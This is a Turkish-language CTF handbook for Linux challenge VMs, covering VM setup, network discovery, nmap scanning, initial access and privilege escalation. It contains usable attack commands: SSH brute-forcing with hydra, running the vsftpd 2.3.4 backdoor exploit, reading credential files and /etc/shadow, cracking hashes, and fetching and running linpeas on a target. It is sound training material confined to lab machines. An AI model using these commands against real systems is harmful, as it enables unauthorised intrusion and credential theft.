# Linux Sanal Makine — CTF El Rehberi

Sana `.ova`, `.vmdk` veya ZIP içinde bir sanal makine verilir. Onu açar, Kali'den bulur, içeri girer ve `root` olursun. Genellikle iki flag vardır: biri normal kullanıcıda, biri `/root` klasöründe.

> Yalnızca yarışmanın verdiği makineye dokun. Makine Windows ise [WindowsVM rehberine](WindowsVM.md) geç; kurulum bölümü (1-3) ikisi için de aynıdır.

## Sırayla yap

- [ ] [1. Makineyi aç](#1-makineyi-aç) (VirtualBox veya VMware)
- [ ] [2. Kali ile aynı ağa koy](#2-kali-ile-aynı-ağa-koy)
- [ ] [3. IP adresini bul](#3-ip-adresini-bul)
- [ ] [4. Açık kapılara bak](#4-açık-kapılara-bak)
- [ ] [5. İçeri gir](#5-içeri-gir)
- [ ] [6. Root ol](#6-root-ol-yetki-yükseltme)

## 1. Makineyi aç

| Dosya | VirtualBox | VMware |
|---|---|---|
| `.ova`, `.ovf` | `File > Import Appliance` → dosyayı seç → `Import` | `File > Open` → dosyayı seç → `Import` |
| `.vmx` + `.vmdk` | Yalnızca `.vmdk` dosyasını kullan (alt satır) | `File > Open` → `.vmx` dosyasını seç |
| Yalnızca `.vmdk`, `.vdi`, `.vhd` | `New` → disk adımında **var olan diski kullan** seçeneği (`Use an Existing Virtual Hard Disk File`) → dosyayı seç | `.vmdk` için: `New Virtual Machine > Custom` → disk adımında `Use an existing virtual disk` |
| `.qcow2` | Önce çevir (aşağıda) | Önce çevir (aşağıda) |
| `.zip`, `.7z`, `.rar` | Önce aç | Önce aç |

```bash
sudo apt install qemu-utils
qemu-img convert -O vmdk challenge.qcow2 challenge.vmdk
```

**Açmadan önce:**

- **Snapshot al.** Makineyi bozarsan tek tıkla geri dönersin. VirtualBox: `Snapshots > Take`. VMware: `VM > Snapshot > Take Snapshot`.
- VMware "I moved it / I copied it" diye sorarsa `I copied it` seç.

**Açılmıyorsa:**

| Hata | Çözüm |
|---|---|
| VMware: "did not pass OVF specification" | `Retry` düğmesine bas |
| "VT-x is disabled", "AMD-V is disabled" | BIOS ayarlarından sanallaştırmayı (Virtualization) aç |
| Siyah ekran, "No bootable medium" | VirtualBox: `Settings > System` → `Enable EFI` ayarını tersine çevir. Diski `SATA` yerine `IDE` denetleyiciye bağla |
| VirtualBox USB hatası | `Settings > USB` → kapat |
| VirtualBox ağ kartı hatası | `Settings > Network` → kartı yeniden seç |
| Birinde açılmıyor | Diğer programda dene |

## 2. Kali ile aynı ağa koy

Kali ve hedef makine **aynı ağda** değilse birbirini görmez. En sık yapılan hata budur.

| | VirtualBox | VMware |
|---|---|---|
| **Önerilen** | İkisini de `Host-only Adapter` yap | İkisini de `NAT` yap |
| Ayar yeri | `Settings > Network > Adapter 1 > Attached to` | `VM > Settings > Network Adapter` |
| İkinci seçenek | İkisini de `NAT Network` yap | İkisini de `Host-only` yap |
| **Dikkat** | Düz `NAT` seçme: makineler birbirini **göremez** | |

- VirtualBox'ta host-only ağı yoksa: `Tools > Network > Host-only Networks > Create`. `DHCP Server` açık olsun.
- VirtualBox'ta Kali'nin internete de çıkması gerekiyorsa: `Adapter 1` Host-only, `Adapter 2` NAT.
- **Kali VMware'de, hedef VirtualBox'ta** ise ikisini de `Bridged` yap.
- `Bridged` seçersen açıklı makine okulun veya yarışmanın ağına çıkar. Mecbur değilsen kullanma.

## 3. IP adresini bul

Önce Kali'nin kendi adresine bak:

```bash
ip -4 a
```

Örneğin Kali `192.168.56.101` ise ağ `192.168.56.0/24` olur. Bu ağda ara:

```bash
sudo netdiscover -r 192.168.56.0/24
nmap -sn 192.168.56.0/24
```

`.1`, `.2`, `.254` ile bitenler ve Kali'nin kendi adresi hedef değildir. Kalan adres hedefindir. Emin değilsen hedefi kapat, tekrar ara; kaybolan adres odur.

Makinenin açılış ekranında da IP yazıyor olabilir, bak.

**Hiç çıkmıyorsa:**

1. İki makinenin ağ ayarı gerçekten aynı mı?
2. Hedefi kapatıp aç, 2 dakika bekle.
3. Ağ kartının türünü değiştir. VirtualBox: `Settings > Network > Advanced > Adapter Type` → `Intel PRO/1000 MT Desktop`.
4. Makine öteki program için hazırlanmış olabilir: VirtualBox yerine VMware (veya tersi) dene. Kart adları farklı olduğu için ağ açılmayabilir.
5. Yarışma görevlisine sor.

## 4. Açık kapılara bak

IP adresini bir kez yaz, sonraki komutları aynen yapıştır:

```bash
IP=192.168.56.102
nmap -sC -sV -p- -T4 -oN tarama.txt $IP
```

Uzun sürerse önce hızlısını çalıştır: `nmap -sV $IP`

| Kapı | Servis | İlk ne yap? |
|---|---|---|
| 21 | FTP | Parolasız gir: `ftp $IP` → kullanıcı `anonymous`, parola boş → `ls -la`, `get dosya` |
| 22 | SSH | Kullanıcı adı ve parola bulunca kullan. İlk hedefin değildir |
| 25, 110, 143 | E-posta | Kullanıcı adı bulmaya yarar. Parola bulunca e-postaları oku |
| 80, 443, 8080 | Web | Tarayıcıda aç → [Web rehberi](Web.md) |
| 111, 2049 | NFS | `showmount -e $IP`, sonra `sudo mount -t nfs $IP:/KLASOR /mnt` |
| 139, 445 | SMB | `smbclient -L //$IP -N`, sonra `smbclient //$IP/PAYLASIM -N` |
| 3306 | MySQL | `mysql -h $IP -u root -p` (parola boş, `root`) |
| 6379 | Redis | `redis-cli -h $IP`, sonra `keys *` |
| Bilinmeyen | | `nc $IP KAPI` ile bağlan, `help` yaz |

**Çoğu makinede giriş web sitesindendir.** Web kapısı varsa önce şunları yap:

```bash
curl -s http://$IP/robots.txt
gobuster dir -u http://$IP -w /usr/share/wordlists/dirb/common.txt -x php,txt,bak,zip
```

Site WordPress ise: `wpscan --url http://$IP -e u,vp` (kullanıcıları ve eski eklentileri gösterir).

Site bir isim istiyorsa (`challenge.local` gibi) Kali'ye tanıt:

```bash
echo "$IP challenge.local" | sudo tee -a /etc/hosts
```

## 5. İçeri gir

**1. Bulduğun her kullanıcı adını ve parolayı not et.** Nerede bulursan bul, **SSH'de dene**:

```bash
ssh kullanici@$IP
```

**2. Kullanıcı adını biliyorsan** parola dene (yasak değilse):

```bash
hydra -l kullanici -P /usr/share/wordlists/rockyou.txt -t 4 ssh://$IP
```

**3. `id_rsa` dosyası bulduysan:**

```bash
chmod 600 id_rsa
ssh -i id_rsa kullanici@$IP
```

Parola sorarsa → [Misc rehberi, Parolalı dosyalar](Misc.md#2-parolalı-dosyalar) (`ssh2john`)

**4. nmap eski bir sürüm gösterdiyse** hazır exploit ara → [5.1. searchsploit](#51-searchsploit-hazır-exploit-bul-ve-kullan)

**5. Sitede komut çalıştırabiliyorsan** ([Command Injection](Web.md#43-command-injection)) önce şunları oku; çoğu zaman SSH parolasını bulursun:

```text
cat /etc/passwd
ls -la /home/*
cat /var/www/html/config.php
cat /var/www/html/wp-config.php
```

**Girdikten sonra** ilk flag'i al: `ls -la ~`, `cat ~/user.txt`

Ekran bozuksa veya `su` çalışmıyorsa:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### 5.1. searchsploit: Hazır exploit bul ve kullan

Kali'de hazır gelir, **internetsiz çalışır**. Exploit yazmazsın; bulur, kopyalar, okur, çalıştırırsın.

**Örnek:** nmap çıktısında `21/tcp open ftp vsftpd 2.3.4` gördün.

**1. Ara.** Program adı ve sürümü yaz:

```bash
searchsploit vsftpd 2.3.4
```

Çıktı buna benzer:

```text
vsftpd 2.3.4 - Backdoor Command Execution              | unix/remote/49757.py
vsftpd 2.3.4 - Backdoor Command Execution (Metasploit) | unix/remote/17491.rb
```

Sağdaki sayı exploit'in numarasıdır. `(Metasploit)` yazan `.rb` dosyasını kopyalama, Metasploit'ten çalıştır (aşağıda).

**2. Bulunduğun klasöre kopyala:**

```bash
searchsploit -m 49757
ls
```

**3. Oku.** Nasıl çalıştırılacağı genelde ilk satırlarda veya `usage` kelimesinin yanında yazar:

```bash
head -40 49757.py
grep -inE 'usage|argv|add_argument|import' 49757.py
```

**4. Çalıştır.** Bu exploit yalnızca hedefin adresini ister:

```bash
python3 49757.py $IP
```

Bağlandıysa `id` yaz. `uid=0(root)` görürsen doğrudan root oldun.

**Aynısı Metasploit ile** (kopyalama gerekmez):

```text
msfconsole
search vsftpd 2.3.4
use exploit/unix/ftp/vsftpd_234_backdoor
set RHOSTS 192.168.56.102
run
```

**Aramada işine yarayanlar:**

| Komut | Ne yapar? |
|---|---|
| `searchsploit apache 2.4.49` | Ad ve sürümle arar |
| `searchsploit -t wordpress plugin` | Yalnızca başlıkta arar |
| `searchsploit --cve 2021-41773` | CVE numarasıyla arar |
| `searchsploit -x 49757` | Kopyalamadan okur (`q` ile çık) |
| `searchsploit -m 49757` | Bulunduğun klasöre kopyalar |

Sonuç çıkmazsa sürümü kısalt: `2.3.4` yerine `2.3`, sonra yalnızca program adı.

**Listeden hangisini seçeyim?**

- Yol `remote` ise dışarıdan **girmek** içindir. `local` ise içerideyken **root olmak** içindir. `webapps` web sitesi içindir. `dos` yalnızca çökertir, işine yaramaz.
- Sürüm nmap'te gördüğünle aynı olsun.
- `.py` ve `.sh` kolaydır; `.c` dosyası önce derlenir.

**Dosya türüne göre çalıştırma:**

| Uzantı | Komut |
|---|---|
| `.py` | `python3 dosya.py` |
| `.sh` | `bash dosya.sh` |
| `.c` | `gcc dosya.c -o exp`, sonra `./exp` |
| `.rb` | Metasploit'te adını ara |
| `.txt` | Oku, içindeki adımları elle uygula |

**Hata verirse:**

| Hata | Çözüm |
|---|---|
| `No module named 'telnetlib'` | `pip install standard-telnetlib --break-system-packages` |
| `No module named 'xyz'` | `pip install xyz --break-system-packages` |
| `Missing parentheses in call to 'print'` | Eski Python 2 betiği: `python2 dosya.py` dene veya listeden başka exploit seç |
| `bad interpreter: ^M` | `sudo apt install dos2unix`, sonra `dos2unix dosya` |
| Hiçbir şey olmadı | Dosyanın içindeki IP ve kapı değerlerini `nano dosya.py` ile değiştir, tekrar dene |

> İnternetten veya listeden aldığın dosyayı çalıştırmadan önce mutlaka oku. Yalnızca yarışmanın verdiği makinede kullan. `local` exploit'ler makineyi çökertebilir, önce snapshot al.

## 6. Root ol (yetki yükseltme)

Sırayla yapıştır. Bir şey bulunca dur ve onu dene.

| Sıra | Komut | Ne arıyorsun? |
|---|---|---|
| 1 | `sudo -l` | `NOPASSWD` yazan program → [GTFOBins](https://gtfobins.org/) → `Sudo` |
| 2 | `find / -perm -4000 -type f 2>/dev/null` | Alışılmadık program → GTFOBins → `SUID` |
| 3 | `getcap -r / 2>/dev/null` | `cap_setuid` → GTFOBins → `Capabilities` |
| 4 | `cat /etc/crontab` | root'un çalıştırdığı, senin değiştirebildiğin betik |
| 5 | `id` | `docker`, `lxd`, `disk`, `adm`, `sudo` grubu |
| 6 | `cat ~/.bash_history; ls -la /home/* /opt /var/backups` | Parola, yedek dosya |
| 7 | `grep -rniE 'pass' /var/www 2>/dev/null` | Veritabanı parolası. **Aynısını `su root` ile dene** |
| 8 | `ls -la /etc/passwd /etc/shadow` | Yazma veya okuma iznin var mı? |
| 9 | `ss -tlnp` | Yalnızca içeriden açık servis |
| 10 | `uname -a; cat /etc/os-release` | Çok eski sistem → `searchsploit linux kernel SÜRÜM` ([nasıl?](#51-searchsploit-hazır-exploit-bul-ve-kullan)) |

Her adımın ayrıntısı: [Linux rehberi, Yetki yükseltme](Linux.md#4-yetki-yükseltme)

**`/etc/shadow` okunuyorsa** root'un parolasını kır. Satırı `hash.txt` dosyasına kaydet:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Hepsini otomatik tara (linPEAS):** [Buradan](https://github.com/peass-ng/PEASS-ng/releases) `linpeas.sh` dosyasını önceden indir.

Kali'de, dosyanın olduğu klasörde:

```bash
python3 -m http.server 8000
```

Hedef makinede (`KALI_IP` yerine Kali'nin adresini yaz):

```bash
cd /tmp
wget http://KALI_IP:8000/linpeas.sh
bash linpeas.sh | tee sonuc.txt
```

Kırmızı-sarı yazılan satırlar en önemlileridir.

**Root oldun mu?** `id` çıktısında `uid=0` yazmalı. Sonra: `cat /root/*.txt`

## 7. Diske dışarıdan bakmak

Makine dosyası sende olduğu için diski çalıştırmadan da okuyabilirsin. **Bazı yarışmalar bunu yasaklar, önce sor.**

```bash
sudo apt install guestfs-tools guestmount
7z x challenge.ova
mkdir -p disk
sudo guestmount -a *.vmdk -i --ro disk
sudo ls -la disk/root disk/home
sudo guestunmount disk
```

## Takıldım

- [ ] `nmap` komutunu `-p-` ile (bütün kapılar) çalıştırdım.
- [ ] Web sitesinin kaynak koduna ve `robots.txt` dosyasına baktım.
- [ ] Gobuster'ı bulduğum alt klasörlerde de çalıştırdım.
- [ ] Bulduğum **her** parolayı **her** kullanıcıda ve SSH'de denedim.
- [ ] Sitedeki isimleri kullanıcı adı olarak denedim.
- [ ] `sudo -l` ve SUID listesini tekrar okudum.
- [ ] Başka bir kullanıcıya geçtiysem 6. bölümü **baştan** yaptım.
- [ ] Makine garip davranıyorsa snapshot'a dönüp tekrar denedim.

> PİTO EduBounty — CTF El Rehberi. Terminal komutları Kali Linux için hazırlanmıştır.
